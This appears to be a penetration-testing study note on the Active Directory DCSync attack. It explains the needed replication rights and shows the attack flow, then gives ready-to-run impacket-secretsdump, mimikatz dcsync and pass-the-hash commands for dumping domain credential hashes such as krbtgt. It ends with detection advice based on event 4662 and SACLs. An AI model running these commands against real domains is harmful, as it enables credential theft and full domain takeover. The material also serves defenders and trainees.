---
note_id: AD-6-06
title: "DCSync"
type: technique
phase: persist
mitre: [T1003.006]
impact_tier: tier-0
state_modifying: false
tools: [mimikatz, impacket]
canvas_node_id: c7117e5a4a34
tags: [active-directory, technique, phase/persist, mitre/T1003.006, tier-0]
---

# DCSync

**MITRE:** `T1003.006`  |  **Phase:** `persist`  |  **Tools:** `mimikatz`, `impacket`
> **Detection:** 4662 with the replication-GUID access mask, from a non-DC source.

---

### Affected object / attribute
**Domain NC root** — extended rights **`DS-Replication-Get-Changes`** and **`DS-Replication-Get-Changes-All`**.

### Concept (deep)
Impersonate a DC over **MS-DRSR**. A real DC replicates password data to you if your principal holds the replication rights. No LSASS touch. By default only **Domain Admins**, **Enterprise Admins**, and **DC machine accounts** hold these rights, but they are often delegated to backup/service accounts.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as principal with repl rights
    participant DC
    A->>DC: DRSUAPI GetNCChanges
    DC-->>A: NTLM hashes, Kerberos keys, pwd history
    A->>A: krbtgt → Golden; DA hash → PTH
```

### Exhaustive commands
```bash
# ── Find who has DCSync rights ──────────────────────────────────────
Get-DomainObjectAcl -Identity "DC=corp,DC=local" -ResolveGUIDs |
  ? {$_.ObjectAceType -eq "DS-Replication-Get-Changes-All"}

# ── Impacket ─────────────────────────────────────────────────────────
impacket-secretsdump corp.local/svc:'Password123!'@10.10.10.5 -just-dc
impacket-secretsdump corp.local/svc:'Password123!'@10.10.10.5 -just-dc-user krbtgt

# ── Mimikatz ─────────────────────────────────────────────────────────
mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt

# ── Pass-the-Hash into secretsdump ───────────────────────────────────
impacket-secretsdump corp.local/svc@10.10.10.5 \
  -hashes aad3b435b51404eeaad3b435b51404ee:<nt> -just-dc
```

### Impact
**krbtgt** → Golden Ticket; **DA hash** → PTH; **any user hash** → offline crack / lateral.

### Detection
**4662** with replication GUID **`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2`** from a **non-DC machine account**. Apply a **SACL** to the domain NC root for the replication rights.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[M5 - Multi-Host - DC Access]] *(replication)*
- **Downstream / Next Steps:** [[Golden ticket]] *(krbtgt hash)*, [[Diamond ticket]] *(krbtgt AES)*, [[Silver ticket]] *(service hash)*
- **Related Concepts:** [[Golden ticket]], [[NTDS.dit extraction]], [[ACL abuse (GenericAll - WriteDACL - ForceChangePassword)]]
- **Tools Used:** [[mimikatz]], [[impacket]]
- **Visual Map:** [[AD.canvas]]
